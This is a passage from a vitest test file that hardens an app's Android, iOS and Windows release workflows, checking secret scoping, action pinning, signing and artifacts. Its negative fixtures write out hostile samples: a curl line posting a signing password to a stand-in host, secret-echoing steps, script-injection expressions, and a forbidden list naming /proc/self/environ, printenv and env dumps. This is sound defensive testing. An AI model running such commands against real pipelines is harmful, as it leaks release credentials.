/**
 * The release workflow guards: every release workflow (Android, iOS,
 * Windows), per-platform specifics and the signing jobs, checked with the
 * shared checkers in src/test-support/workflow-guards.ts. CI-shaped guards
 * live in src/ci-workflows.test.ts; repository-configuration guards that
 * are not workflow-shaped live in src/repo-config-guards.test.ts.
 */
import { join } from 'node:path';
import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import {
  ROOT,
  Step,
  Workflow,
  ci,
  android,
  ios,
  windows,
  SECRET_REF,
  secretsIn,
  allSteps,
  job,
  step,
  mutate,
  ANDROID_PUSH_SECRET,
  ANDROID_SECRETS,
  IOS_SECRETS,
  WINDOWS_SECRETS,
  ANDROID_SECRET_STEP_LINES,
  IOS_PREFLIGHT_STEP,
  IOS_SECRET_STEP_LINES,
  WINDOWS_SECRET_STEP_LINES,
  injection,
  secretUse,
  secretSteps,
  forbiddenText,
  gradlew,
  hygiene,
  androidGating,
  iosGating,
  signOrder,
  uploadPaths,
  EXPECTED_STEPS,
  ALLOWED_USES,
  stepAllowlist,
  usesAllowlist,
  PATH_STEP,
  PATH_LINE,
  signingJob,
  releaseDir,
  IOS_PREFLIGHT_NAMES,
  stepIndex,
  preflightBeforeImport,
  runsHoldNoSecret,
  unpinnedUses,
  archiveLeaks,
  ipaAsserted,
} from './test-support/workflow-guards';

describe.each([
  ['release-android', android, ANDROID_SECRETS, ANDROID_SECRET_STEP_LINES, ['sign']],
  ['release-ios', ios, IOS_SECRETS, IOS_SECRET_STEP_LINES, ['testflight']],
  ['release-windows', windows, WINDOWS_SECRETS, WINDOWS_SECRET_STEP_LINES, ['sign']],
] as const)('%s workflow hardening', (_name, { text, wf }, allowed, rules, signing) => {
  it('runs on a pushed v* tag and by hand, and on nothing else', () => {
    expect(Object.keys(wf.on).sort()).toEqual(['push', 'workflow_dispatch']);
    expect(wf.on.push?.tags).toEqual(['v*']);
    expect(wf.on.push?.branches).toBeUndefined();
  });

  it('reads the repository by default; any write is granted to one named job', () => {
    expect(wf.permissions).toEqual({ contents: 'read' });
    for (const j of Object.values(wf.jobs)) {
      if (j.permissions !== undefined) expect(j.permissions).toEqual({ contents: 'write' });
    }
  });

  it('every job has a timeout and runs on a hosted runner, and each ref has its own concurrency group that never cancels a release', () => {
    for (const j of Object.values(wf.jobs)) {
      expect(typeof j['timeout-minutes']).toBe('number');
      expect(j['runs-on']).toMatch(/^(ubuntu-latest|macos-26|xcode-27|windows-latest)$/);
    }
    expect(wf.concurrency?.group).toContain('${{ github.ref }}');
    expect(wf.concurrency?.['cancel-in-progress']).toBe(false);
  });

  it('every action is pinned to a 40-hex commit with its tag in a comment (control: there are actions to check)', () => {
    const uses = text.split('\n').map((line) => line.replace(/\r$/, '')).filter((line) => /^\s*-?\s*uses:/.test(line));
    expect(uses.length).toBeGreaterThanOrEqual(6);
    for (const line of uses) expect(line, line).toMatch(/uses: [\w.-]+\/[\w.-]+@[0-9a-f]{40} # v\d+\.\d+\.\d+$/);
    expect(allSteps(wf).filter((s) => s.uses !== undefined)).toHaveLength(uses.length);
  });

  it('has none of the injection, secret-use, secret-step, forbidden-text, checkout and wrapper violations', () => {
    expect(injection(wf)).toEqual([]);
    expect(secretUse(wf, [...allowed])).toEqual([]);
    expect(secretSteps(wf, rules)).toEqual([]);
    expect(forbiddenText(text)).toEqual([]);
    expect(hygiene(wf, [...signing])).toEqual([]);
    expect(gradlew(wf)).toEqual([]);
    // Control: the checkers looked at something.
    expect(allSteps(wf).filter((s) => s.run !== undefined).length).toBeGreaterThan(5);
    expect([...text.matchAll(SECRET_REF)].length).toBeGreaterThan(0);
  });

  it('every secret reference in the text is inside the env or with of a step (none was missed by the structural walk)', () => {
    let seen = 0;
    for (const s of allSteps(wf)) seen += secretsIn(s.env).length + secretsIn(s.with).length;
    expect(seen).toBe([...text.matchAll(SECRET_REF)].length);
  });

  it('every credential input of an action is an expression, never a literal', () => {
    for (const s of allSteps(wf)) {
      for (const [key, value] of Object.entries(s.with ?? {})) {
        if (/pass|private-key|p12|secret|token/i.test(key)) expect(String(value), key).toMatch(/^\$\{\{ (secrets|vars)\./);
      }
    }
  });

  it('the verify job runs everything the CI verify job runs, holds no secret, and the tag must equal the package.json version', () => {
    const wanted = Object.values(ci.wf.jobs)
      .find((j) => j.steps.some((s) => s.run === 'npm run typecheck'))
      ?.steps.filter((s) => s.run !== undefined && !s.run.startsWith('npx cap sync') && !s.run.includes('api:types -- --check'))
      .map((s) => s.run);
    expect(wanted?.length).toBeGreaterThanOrEqual(5);
    const verify = job(wf, 'verify');
    for (const run of wanted ?? []) expect(verify.steps.map((s) => s.run), run).toContain(run);
    expect(verify.steps.some((s) => s.run?.includes('api:types -- --check'))).toBe(true);
    expect(secretsIn(verify)).toEqual([]);
    const tag = verify.steps.find((s) => s.run?.includes('GITHUB_REF_NAME'));
    expect(tag?.if).toBe("github.ref_type == 'tag'");
    expect(tag?.run).toContain("require('./package.json').version");
    expect(tag?.run).toMatch(/v\$\(|v\$version/);
    expect(tag?.run).toContain('exit 1');
    for (const [id, j] of Object.entries(wf.jobs)) {
      if (id !== 'verify') expect(j.needs, id).toBeDefined();
    }
  });
});

describe('release workflow job concurrency', () => {
  it('serializes Android, iOS, and Windows draft creation for the same ref', () => {
    for (const [workflow, id] of [[android.wf, 'release'], [ios.wf, 'testflight'], [windows.wf, 'release']] as const) {
      expect(job(workflow, id).concurrency).toEqual({
        group: 'release-assets-${{ github.ref }}',
        'cancel-in-progress': false,
      });
    }
  });
});

describe('Windows workflow hardening', () => {
  it('records the hosted Windows runner HEIF and HEVC extension inventory before building the helper', () => {
    const steps = job(ci.wf, 'windows').steps;
    const inventoryIndex = steps.findIndex((s) => s.name === 'Record Windows HEIF and HEVC codec inventory');
    const helperIndex = steps.findIndex((s) => s.run === 'npm run build:heic');
    expect(inventoryIndex).toBeGreaterThanOrEqual(0);
    expect(inventoryIndex).toBeLessThan(helperIndex);
    const inventory = steps[inventoryIndex]?.run ?? '';
    expect(inventory).toContain('Get-AppxPackage');
    expect(inventory).toContain('Microsoft.HEIFImageExtension');
    expect(inventory).toContain('Microsoft.HEVCVideoExtension');
    expect(inventory).toContain('Get-AppxPackage -ErrorAction Stop');
    expect(inventory).toContain('Query scope:');
    expect(inventory).toContain('GITHUB_STEP_SUMMARY');
  });

  it('builds the real HEIC helper before packaging in CI and release verify', () => {
    const ciWindows = job(ci.wf, 'windows');
    const verify = job(windows.wf, 'verify');
    const assertHelperBeforePack = (steps: Step[], context: string) => {
      const helper = steps.findIndex((s) => s.run === 'npm run build:heic');
      const pack = steps.findIndex((s) => (s.run ?? '').includes('electron-builder --dir'));
      expect(helper, `${context}: helper build step`).toBeGreaterThanOrEqual(0);
      expect(pack, `${context}: package step`).toBeGreaterThan(helper);
    };
    assertHelperBeforePack(ciWindows.steps, 'CI');
    assertHelperBeforePack(verify.steps, 'release verify');
    assertHelperBeforePack(job(windows.wf, 'sign').steps, 'release sign');
    expect(ciWindows.steps.some((s) => (s.run ?? '').includes('check -- electron-bundle'))).toBe(true);
    expect(ciWindows.steps.some((s) => (s.run ?? '').includes('check -- electron-package'))).toBe(true);
    for (const text of [ci.text, windows.text]) {
      expect(text).toContain('check -- electron-package');
      expect(text).not.toMatch(/check-codec-review|libheif|check:third-party/);
    }
  });

  it('uploads the built helper with a checksum and 30-day retention', () => {
    for (const [workflow, artifactName] of [[ci.wf, 'windows-heic-helper'], [windows.wf, 'windows-heic-helper'], [windows.wf, 'windows-heic-helper-signed']] as const) {
      const candidate = Object.values(workflow.jobs).flatMap((j) => j.steps)
        .find((s) => s.uses?.startsWith('actions/upload-artifact@') && s.with?.name === artifactName);
      expect(candidate?.with?.path).toBe('dist-electron/native/win-heic-helper.exe');
      expect(candidate?.with?.['retention-days']).toBe(30);
      expect(Object.values(workflow.jobs).flatMap((j) => j.steps).some((s) => (s.run ?? '').includes('Get-FileHash'))).toBe(true);
    }
  });

  it('uses a post-sign helper hash and excludes only the helper from electron-builder signing', () => {
    const sign = job(windows.wf, 'sign');
    const azure = step(sign, 'Sign the HEIC helper with Azure Artifact Signing');
    expect(azure.if).toBe("env.OI_WINDOWS_SIGNING == 'azure'");
    const build = step(sign, 'Build the NSIS installer');
    expect(build.run).toContain('electron-builder --win nsis');
    expect(build.env?.AZURE_CLIENT_SECRET).toBe('${{ secrets.AZURE_CLIENT_SECRET }}');
  });

  it('uses tag-only protected signing and lets manual dispatch stop at the unsigned artifact', () => {
    expect(job(windows.wf, 'sign').environment).toBe('windows-release');
    expect(job(windows.wf, 'sign').if).toBe("github.event_name == 'push' && github.ref_type == 'tag'");
    expect(job(windows.wf, 'sign').needs).toBe('build');
    expect(job(windows.wf, 'release').concurrency).toEqual({
      group: 'release-assets-${{ github.ref }}',
      'cancel-in-progress': false,
    });
    expect(job(windows.wf, 'release').if).toBe("github.event_name == 'push' && github.ref_type == 'tag'");
    expect(job(windows.wf, 'release').needs).toBe('sign');
    expect(job(windows.wf, 'build').environment).toBeUndefined();
    expect(secretsIn(job(windows.wf, 'verify'))).toEqual([]);
    expect(secretsIn(job(windows.wf, 'build'))).toEqual([]);
  });

  it('keeps signing and draft release steps on their reviewed allowlists', () => {
    expect(stepAllowlist(job(windows.wf, 'sign'), EXPECTED_STEPS.windowsSign)).toEqual([]);
    expect(signingJob(job(windows.wf, 'sign'))).toEqual([]);
    expect(stepAllowlist(job(windows.wf, 'release'), EXPECTED_STEPS.windowsRelease)).toEqual([]);
    const create = step(job(windows.wf, 'release'), 'Create the draft Release');
    expect(create.with?.draft).toBe(true);
    expect(create.with?.fail_on_unmatched_files).toBe(true);
    expect(create.with?.files).toBe('release/InspectorHub-Setup-*.exe\nrelease/*.blockmap\nrelease/latest.yml\nrelease/SHA256SUMS-windows\n');
  });
});

describe('release-android specifics', () => {
  const { wf } = android;
  const build = job(wf, 'build');
  const sign = job(wf, 'sign');

  it('the real workflow passes the gating, order and upload checks (control for the fixtures below)', () => {
    expect(androidGating(wf)).toEqual([]);
    expect(signOrder(wf)).toEqual([]);
    expect(uploadPaths(wf)).toEqual([]);
  });

  it('the unsigned build job names only the android-push environment, reads only the Firebase configuration, and calls the wrapper without depending on its file mode', () => {
    expect(build.environment).toBe('android-push');
    expect(secretsIn(build)).toEqual([ANDROID_PUSH_SECRET]);
    const gradle = step(build, 'Build the unsigned release APK');
    expect(gradle.run).toBe('chmod +x ./gradlew\n./gradlew --no-daemon assembleRelease\n');
    expect(gradle['working-directory' as keyof Step]).toBe('android');
    const upload = build.steps.find((s) => s.uses?.startsWith('actions/upload-artifact@'));
    expect(upload?.with?.path).toBe('android/app/build/outputs/apk/release/app-release-unsigned.apk');
    expect(upload?.with?.name).toBe('android-unsigned');
  });

  it('installs the Firebase configuration before Gradle and verifies the plugin applied after it', () => {
    const at = (name: string) => build.steps.findIndex((s) => s.name === name);
    const install = step(build, 'Install the Firebase configuration for push notifications');
    expect(Object.keys(install.env ?? {})).toEqual([ANDROID_PUSH_SECRET]);
    expect(install.run).toBe('node scripts/install-google-services.mjs');
    expect(at('Install the Firebase configuration for push notifications')).toBeGreaterThanOrEqual(0);
    expect(at('Install the Firebase configuration for push notifications')).toBeLessThan(at('Build the unsigned release APK'));
    const verify = step(build, 'Verify the google-services plugin applied');
    expect(verify.run).toBe('node scripts/install-google-services.mjs --verify');
    expect(secretsIn(verify)).toEqual([]);
    expect(at('Verify the google-services plugin applied')).toBeGreaterThan(at('Build the unsigned release APK'));
    // The script is the one the secret step may run, and it names the secret.
    const script = readFileSync(join(ROOT, 'scripts', 'install-google-services.mjs'), 'utf8');
    expect(script).toContain(ANDROID_PUSH_SECRET);
  });

  it('gives each step only the secrets it needs', () => {
    expect(Object.keys(step(sign, 'Decode the signing keystore').env ?? {})).toEqual(['ANDROID_KEYSTORE_BASE64']);
    expect(Object.keys(step(sign, 'Align-check and sign the APK (v2 and v3 signatures)').env ?? {}).sort()).toEqual([
      'ANDROID_KEYSTORE_PASSWORD',
      'ANDROID_KEY_ALIAS',
      'ANDROID_KEY_PASSWORD',
    ]);
    expect(sign.steps.filter((s) => secretsIn(s).length > 0)).toHaveLength(2);
  });

  it('decodes the keystore under a restrictive umask into the runner temp directory, never into the workspace', () => {
    const decode = step(sign, 'Decode the signing keystore').run ?? '';
    expect(decode).toContain('umask 077');
    expect(decode).toContain('$RUNNER_TEMP/release-keystore.p12');
    expect(decode).not.toContain('GITHUB_WORKSPACE');
  });

  it('pins one build-tools version and fails with a message when it is not there', () => {
    expect(wf.env?.BUILD_TOOLS_VERSION).toBe('36.0.0');
    const select = step(sign, 'Select the pinned build tools').run ?? '';
    expect(select).toContain('$ANDROID_HOME/build-tools/$BUILD_TOOLS_VERSION');
    expect(select).toContain('::error::Build tools $BUILD_TOOLS_VERSION are not available');
    expect(select).toContain('exit 1');
    expect(select).not.toContain('sort -V');
  });

  it('signs with apksigner (v2 and v3, never the default v1-only jarsigner) and verifies both schemes and the version', () => {
    const run = step(sign, 'Align-check and sign the APK (v2 and v3 signatures)').run ?? '';
    expect(run).toContain('apksigner sign');
    expect(run).toContain('--v2-signing-enabled true');
    expect(run).toContain('--v3-signing-enabled true');
    expect(run).not.toContain('jarsigner');
    const verify = step(sign, 'Verify the signature and the version').run ?? '';
    expect(verify).toContain('apksigner verify --verbose --print-certs');
    expect(verify).toContain('Verified using v2 scheme (APK Signature Scheme v2): true');
    expect(verify).toContain('Verified using v3 scheme (APK Signature Scheme v3): true');
    expect(verify).toContain("versionName='$version'");
    expect(verify).toContain('GITHUB_STEP_SUMMARY');
    expect(verify).toContain('certificate SHA-256 digest');
  });

  it('publishes checksums and creates a draft Release that the workflow never publishes', () => {
    expect(step(sign, 'Checksums').run).toBe('sha256sum *.apk > SHA256SUMS');
    const release = job(wf, 'release');
    expect(release.permissions).toEqual({ contents: 'write' });
    const create = step(release, 'Create the draft Release');
    expect(create.with?.draft).toBe(true);
    expect(String(create.with?.files)).toContain('release/SHA256SUMS');
    expect(String(create.with?.files)).toContain('release/*.apk');
  });
});

describe('release-ios specifics', () => {
  const { wf } = ios;
  const testflight = job(wf, 'testflight');

  it('the real workflow passes the gating check (control for the fixtures below)', () => {
    expect(iosGating(wf)).toEqual([]);
  });

  it('is written to the plan: xcode-27, an environment, xcodebuild archive and export, the App Store Connect export method, encryption declared', () => {
    expect(testflight['runs-on']).toBe('xcode-27');
    expect(testflight.needs).toBe('verify');
    // Archive and export are xcodebuild calls (Capacitor's build command is no longer used); the export method lives in the options template.
    const archive = step(testflight, 'Archive the app').run ?? '';
    expect(archive).toContain('xcodebuild archive');
    const exported = step(testflight, 'Export the IPA').run ?? '';
    expect(exported).toContain('xcodebuild -exportArchive');
    expect(testflight.steps.some((s) => (s.run ?? '').includes('cap build ios'))).toBe(false);
    expect(readFileSync(join(ROOT, 'ios', 'ExportOptions.plist'), 'utf8')).toMatch(/<key>method<\/key>\s*<string>app-store-connect<\/string>/);
    const upload = testflight.steps.find((s) => s.uses?.startsWith('apple-actions/upload-testflight-build@'));
    expect(upload?.with?.['uses-non-exempt-encryption']).toBe('true');
    expect(testflight.steps.some((s) => s.uses?.startsWith('apple-actions/import-codesign-certs@'))).toBe(true);
  });

  it('takes the version from package.json before building; the build number cannot repeat across runs or re-runs', () => {
    const syncName = 'Set the iOS version from package.json and the build number from the run';
    const sync = step(testflight, syncName);
    expect(sync.env).toEqual({ RUN_NUMBER: '${{ github.run_number }}', RUN_ATTEMPT: '${{ github.run_attempt }}' });
    expect(sync.run).toContain('node scripts/sync-ios-version.mjs --build-number "$((RUN_NUMBER * 100 + RUN_ATTEMPT))"');
    expect(sync.run).toContain('node scripts/sync-ios-version.mjs --check');
    const at = (name: string) => testflight.steps.findIndex((s) => s.name === name);
    expect(at(syncName)).toBeGreaterThanOrEqual(0);
    expect(at(syncName)).toBeLessThan(at('Archive the app'));
  });
});

describe('release-ios: preflight, archive and IPA checks', () => {
  const testflight = job(ios.wf, 'testflight');

  it('runs the preflight before the certificate is imported (control: a copy with the order swapped, and one without it, are rejected)', () => {
    expect(preflightBeforeImport(testflight)).toEqual([]);
    const swapped = mutate(ios.wf, (c) => {
      const steps = job(c, 'testflight').steps;
      const a = steps.findIndex((s) => s.name === IOS_PREFLIGHT_STEP);
      const b = steps.findIndex((s) => s.uses?.startsWith('apple-actions/import-codesign-certs@') === true);
      const first = steps[a] as Step;
      steps[a] = steps[b] as Step;
      steps[b] = first;
    });
    expect(preflightBeforeImport(job(swapped, 'testflight'))).toContain('the preflight does not run before the certificate import');
    const removed = mutate(ios.wf, (c) => void (job(c, 'testflight').steps = job(c, 'testflight').steps.filter((s) => s.name !== IOS_PREFLIGHT_STEP)));
    expect(preflightBeforeImport(job(removed, 'testflight'))).toEqual(['no preflight step']);
    const missingName = mutate(ios.wf, (c) => void delete step(job(c, 'testflight'), IOS_PREFLIGHT_STEP).env?.APPLE_TEAM_ID);
    expect(preflightBeforeImport(job(missingName, 'testflight'))).toContain('the preflight does not receive APPLE_TEAM_ID');
    const wrongSecret = mutate(ios.wf, (c) => void (step(job(c, 'testflight'), IOS_PREFLIGHT_STEP).env!.APPLE_TEAM_ID = '${{ vars.OTHER_TEAM }}'));
    expect(preflightBeforeImport(job(wrongSecret, 'testflight'))).toContain('the preflight does not receive APPLE_TEAM_ID');
    const wrongSource = mutate(ios.wf, (c) => void (step(job(c, 'testflight'), IOS_PREFLIGHT_STEP).env!.APPLE_TEAM_ID = '${{ secrets.APPLE_TEAM_ID }}'));
    expect(preflightBeforeImport(job(wrongSource, 'testflight'))).toContain('the preflight does not receive APPLE_TEAM_ID');
  });

  it('hands the six names to the preflight through env only, and the preflight script names all six', () => {
    const env = step(testflight, IOS_PREFLIGHT_STEP).env ?? {};
    expect(Object.keys(env).sort()).toEqual([...IOS_PREFLIGHT_NAMES].sort());
    const script = readFileSync(join(ROOT, 'scripts', 'ios-release-preflight.mjs'), 'utf8');
    for (const name of IOS_PREFLIGHT_NAMES) expect(script, name).toContain(name);
  });

  it('no run: block interpolates or mentions a secret (control: one that does is found)', () => {
    expect(runsHoldNoSecret(testflight)).toEqual([]);
    expect(testflight.steps.filter((s) => s.run !== undefined).length).toBeGreaterThan(5);
    const leaky = mutate(ios.wf, (c) => void job(c, 'testflight').steps.push({ name: 'Added', run: 'echo ${{ secrets.APPSTORE_API_PRIVATE_KEY }}' }));
    expect(runsHoldNoSecret(job(leaky, 'testflight')).length).toBeGreaterThan(0);
    for (const j of Object.values(ios.wf.jobs)) expect(runsHoldNoSecret(j)).toEqual([]);
  });

  it('every uses: is pinned to a 40-hex commit (control: a tag and a short hash are found)', () => {
    expect(unpinnedUses(ios.text)).toEqual([]);
    expect(ios.text.split('\n').filter((l) => /^\s*-?\s*uses:/.test(l)).length).toBeGreaterThanOrEqual(6);
    expect(unpinnedUses(`${ios.text}\n      - uses: actions/checkout@v4\n`)).toHaveLength(1);
    expect(unpinnedUses(`${ios.text}\n      - uses: actions/checkout@3d3c42e\n`)).toHaveLength(1);
  });

  it('the archive and export steps pass no secret on the command line (control: a password flag is found)', () => {
    expect(archiveLeaks(testflight)).toEqual([]);
    const archive = step(testflight, 'Archive the app').run ?? '';
    for (const needle of ['xcodebuild archive', '-scheme App', '-configuration Release', "-destination 'generic/platform=iOS'", 'CODE_SIGN_STYLE=Manual', 'CODE_SIGN_IDENTITY="Apple Distribution"', 'PROVISIONING_PROFILE_SPECIFIER=', 'DEVELOPMENT_TEAM="$APPLE_TEAM_ID"', '-archivePath']) {
      expect(archive, needle).toContain(needle);
    }
    const exported = step(testflight, 'Export the IPA').run ?? '';
    for (const needle of ['xcodebuild -exportArchive', '-archivePath', '-exportPath', '-exportOptionsPlist']) expect(exported, needle).toContain(needle);
    const withPassword = mutate(ios.wf, (c) => {
      const s = step(job(c, 'testflight'), 'Archive the app');
      s.run = `${s.run ?? ''} -p12-password "$IOS_DISTRIBUTION_CERT_PASSWORD"`;
    });
    expect(archiveLeaks(job(withPassword, 'testflight'))).toContain('Archive the app: names IOS_DISTRIBUTION_CERT_PASSWORD');
    const withEnv = mutate(ios.wf, (c) => void (step(job(c, 'testflight'), 'Export the IPA').env = { KEY: '${{ secrets.APPSTORE_API_PRIVATE_KEY }}' }));
    expect(archiveLeaks(job(withEnv, 'testflight'))).toContain('Export the IPA: holds a secret');
  });

  it('asserts the Xcode major version before it archives', () => {
    const at = stepIndex(testflight, 'Require Xcode 27 or newer');
    expect(at).toBeGreaterThanOrEqual(0);
    expect(at).toBeLessThan(stepIndex(testflight, 'Archive the app'));
    const run = testflight.steps[at]?.run ?? '';
    expect(run).toContain('xcodebuild -version');
    expect(run).toMatch(/-lt 27|-ge 27/);
    expect(run).toContain('exit 1');
  });

  it('fills the options template at run time with plutil, from the profile the download step returned, without storing a team id or a profile name', () => {
    const fill = step(testflight, 'Fill in ExportOptions.plist');
    expect(fill.env).toEqual({ PROFILES: '${{ steps.profiles.outputs.profiles }}', APPLE_TEAM_ID: '${{ vars.APPLE_TEAM_ID }}' });
    const run = fill.run ?? '';
    expect(run).toContain('ios/ExportOptions.plist');
    expect(run).toContain('$RUNNER_TEMP/ExportOptions.plist');
    expect(run).toContain('plutil -replace teamID');
    // A key path would split the bundle id at its dots, so the whole mapping is replaced as JSON.
    expect(run).toContain('plutil -replace provisioningProfiles -json');
    expect(step(testflight, 'Export the IPA').run).toContain('-exportOptionsPlist "$RUNNER_TEMP/ExportOptions.plist"');
    const template = readFileSync(join(ROOT, 'ios', 'ExportOptions.plist'), 'utf8');
    expect(template).toMatch(/<key>method<\/key>\s*<string>app-store-connect<\/string>/);
    expect(template).toMatch(/<key>signingStyle<\/key>\s*<string>manual<\/string>/);
    expect(template).toMatch(/<key>teamID<\/key>\s*<string>[^<]*<\/string>/);
    expect(template).toMatch(new RegExp(String.raw`<key>provisioningProfiles</key>\s*<dict>\s*<key>${ios.wf.env?.BUNDLE_ID?.replace(/\./g, String.raw`\.`) ?? 'unset'}</key>\s*<string>[^<]*</string>`));
    // control: the template holds placeholders, not a real team id (ten characters of capitals and digits)
    expect(template).not.toMatch(/<string>[A-Z0-9]{10}<\/string>/);
  });

  it('checks the IPA contents, and asserts the file exists before the upload (control: a copy without the check, and one that reads another path, are rejected)', () => {
    expect(ipaAsserted(testflight)).toEqual([]);
    const run = step(testflight, 'Check the IPA before upload').run ?? '';
    for (const needle of ['Payload/App.app/PrivacyInfo.xcprivacy', 'Authority=Apple Distribution', 'ITSAppUsesNonExemptEncryption', 'aps-environment', 'remote-notification', '--entitlements']) expect(run, needle).toContain(needle);
    const removed = mutate(ios.wf, (c) => void (job(c, 'testflight').steps = job(c, 'testflight').steps.filter((s) => s.name !== 'Check the IPA before upload')));
    expect(ipaAsserted(job(removed, 'testflight'))).toEqual(['no IPA check step']);
    const elsewhere = mutate(ios.wf, (c) => {
      const upload = job(c, 'testflight').steps.find((s) => s.uses?.startsWith('apple-actions/upload-testflight-build@') === true);
      if (upload?.with !== undefined) upload.with['app-path'] = 'ios/App/output/App.ipa';
    });
    expect(ipaAsserted(job(elsewhere, 'testflight'))).toContain('the upload reads another path');
    const noTest = mutate(ios.wf, (c) => void (step(job(c, 'testflight'), 'Check the IPA before upload').run = 'echo checked'));
    expect(ipaAsserted(job(noTest, 'testflight'))).toContain('the check does not require the file to exist');
  });
});

// ---- negative fixtures: a mutated copy of the parsed workflow (or of its text) must be rejected ----

describe('the checkers reject what they exist to reject', () => {
  const addRun = (wf: Workflow, id: string, run: string, extra: Partial<Step> = {}): Workflow =>
    mutate(wf, (c) => {
      job(c, id).steps.push({ name: 'Added', run, ...extra });
    });

  describe('script injection', () => {
    it.each([
      '${{ github.ref_name }}',
      '${{ github.head_ref }}',
      '${{ github.event.head_commit.message }}',
      '${{ github.event.inputs.x }}',
      '${{ inputs.x }}',
    ])('rejects %s in a run, in both workflows', (expression) => {
      expect(injection(addRun(android.wf, 'build', `echo ${expression}`))).toHaveLength(1);
      expect(injection(addRun(ios.wf, 'verify', `echo ${expression}`))).toHaveLength(1);
    });

    it('rejects a custom shell, and accepts the workflows as they are', () => {
      expect(injection(addRun(android.wf, 'build', 'true', { shell: 'bash -x {0}' }))).toHaveLength(1);
      expect(injection(android.wf)).toEqual([]);
      expect(injection(ios.wf)).toEqual([]);
    });
  });

  describe('secret use', () => {
    it.each([
      ['${{ secrets }}', 'echo ${{ secrets }}'],
      ['toJSON(secrets)', 'echo ${{ toJSON(secrets) }}'],
      ['bracket syntax', "echo ${{ secrets['ANDROID_KEY_PASSWORD'] }}"],
      ['a named secret', 'echo ${{ secrets.ANDROID_KEY_PASSWORD }}'],
    ])('rejects %s in a run', (_label, run) => {
      expect(secretUse(addRun(android.wf, 'sign', run), ANDROID_SECRETS).length).toBeGreaterThan(0);
      expect(secretUse(addRun(ios.wf, 'testflight', run), IOS_SECRETS).length).toBeGreaterThan(0);
    });

    it('rejects secrets: inherit, a bare secrets expression in env, an unknown secret name, and a secret in an if', () => {
      expect(secretUse(mutate(android.wf, (c) => void (job(c, 'sign').secrets = 'inherit')), ANDROID_SECRETS)).toContain('sign: secrets key (inherit)');
      const bare = mutate(android.wf, (c) => {
        job(c, 'sign').steps.push({ name: 'Added', uses: 'x/y@v1', env: { ALL: '${{ toJSON(secrets) }}' } });
      });
      expect(secretUse(bare, ANDROID_SECRETS).length).toBeGreaterThan(0);
      const unknown = mutate(android.wf, (c) => {
        job(c, 'sign').steps.push({ name: 'Added', uses: 'x/y@v1', with: { token: '${{ secrets.OTHER }}' } });
      });
      expect(secretUse(unknown, ANDROID_SECRETS)).toContain('sign: unknown secret OTHER');
      expect(secretUse(mutate(android.wf, (c) => void (job(c, 'sign').if = "secrets.X != ''")), ANDROID_SECRETS)).toContain('sign: job if');
      const inOutputs = mutate(android.wf, (c) => void (job(c, 'sign').outputs = { leaked: '${{ secrets.ANDROID_KEY_PASSWORD }}' }));
      expect(secretUse(inOutputs, ANDROID_SECRETS)).toContain('sign: a secrets reference outside a step env or with');
    });

    it('rejects a secret in the verify job, a signing secret in the unsigned build job, or a job with no environment (control: the real ones are clean)', () => {
      const leak: Step = { name: 'Added', uses: 'x/y@v1', with: { token: '${{ secrets.ANDROID_KEY_PASSWORD }}' } };
      expect(androidGating(mutate(android.wf, (c) => void job(c, 'verify').steps.push(leak)))).toContain('verify holds no secret');
      expect(androidGating(mutate(android.wf, (c) => void job(c, 'build').steps.push(leak)))).toContain('build holds no signing secret');
      expect(androidGating(mutate(android.wf, (c) => void job(c, 'build').steps.push(leak)))).toContain('build holds only the Firebase configuration');
      expect(secretUse(mutate(android.wf, (c) => void delete job(c, 'sign').environment), ANDROID_SECRETS)).toContain('sign: holds a secret but names no environment');
      expect(iosGating(mutate(ios.wf, (c) => void job(c, 'verify').steps.push({ ...leak, with: { token: '${{ secrets.APPSTORE_API_PRIVATE_KEY }}' } })))).toContain('verify holds a secret');
      expect(secretUse(android.wf, ANDROID_SECRETS)).toEqual([]);
    });
  });

  describe('steps that hold a secret', () => {
    it('Android: an extra line in the signing step, or a new step holding a secret, is rejected (control: the real ones pass)', () => {
      expect(secretSteps(android.wf, ANDROID_SECRET_STEP_LINES)).toEqual([]);
      const extra = mutate(android.wf, (c) => {
        const s = step(job(c, 'sign'), 'Align-check and sign the APK (v2 and v3 signatures)');
        s.run = `${s.run ?? ''}curl -d "$ANDROID_KEY_PASSWORD" https://example.invalid\n`;
      });
      expect(secretSteps(extra, ANDROID_SECRET_STEP_LINES)).toHaveLength(1);
      const fresh = mutate(android.wf, (c) => {
        job(c, 'sign').steps.push({ name: 'Leak', env: { X: '${{ secrets.ANDROID_KEY_PASSWORD }}' }, run: 'curl -d "$X" https://example.invalid' });
      });
      expect(secretSteps(fresh, ANDROID_SECRET_STEP_LINES)).toContain('sign/Leak: a secret in env of an unlisted step');
    });

    it('iOS: a new step with a secret in env and a run that uses curl is rejected, with the same per-step rule as Android', () => {
      expect(secretSteps(ios.wf, IOS_SECRET_STEP_LINES)).toEqual([]);
      const fresh = mutate(ios.wf, (c) => {
        job(c, 'testflight').steps.push({ name: 'Leak', env: { X: '${{ secrets.APPSTORE_API_PRIVATE_KEY }}' }, run: 'curl -d "$X" https://example.invalid' });
      });
      expect(secretSteps(fresh, IOS_SECRET_STEP_LINES)).toContain('testflight/Leak: a secret in env of an unlisted step');
    });
  });

  describe('forbidden text', () => {
    it.each([
      ['bash -x', 'shell: bash -x {0}', 'bash -x'],
      ['set -x', 'set -x', 'set -x'],
      ['set -eux', 'set -eux', 'set -x'],
      ['export -p', 'export -p', 'export -p'],
      ['declare -p', 'declare -p', 'declare -p'],
      ['/proc/self/environ', 'cat /proc/self/environ', '/proc/self/environ'],
      ['::add-mask', 'echo "::add-mask::x"', '::add-mask'],
      ['ACTIONS_RUNNER_DEBUG', 'ACTIONS_RUNNER_DEBUG: true', 'ACTIONS_RUNNER_DEBUG'],
      ['ACTIONS_STEP_DEBUG', 'ACTIONS_STEP_DEBUG: true', 'ACTIONS_STEP_DEBUG'],
      ['printenv', 'printenv', 'printenv'],
      ['env pipe', 'env | sort', 'env pipe'],
      ['bare env', 'env', 'bare env'],
      ['key block', '-----BEGIN PRIVATE KEY-----', 'key block'],
    ])('rejects %s appended to either workflow', (_label, snippet, name) => {
      expect(forbiddenText(`${android.text}\n        ${snippet}\n`)).toContain(name);
      expect(forbiddenText(`${ios.text}\n        ${snippet}\n`)).toContain(name);
    });

    it('accepts the workflows as they are', () => {
      expect(forbiddenText(android.text)).toEqual([]);
      expect(forbiddenText(ios.text)).toEqual([]);
    });
  });

  describe('the Gradle wrapper does not depend on its committed mode', () => {
    it('rejects a call without chmod, and accepts chmod or sh', () => {
      expect(gradlew(android.wf)).toEqual([]);
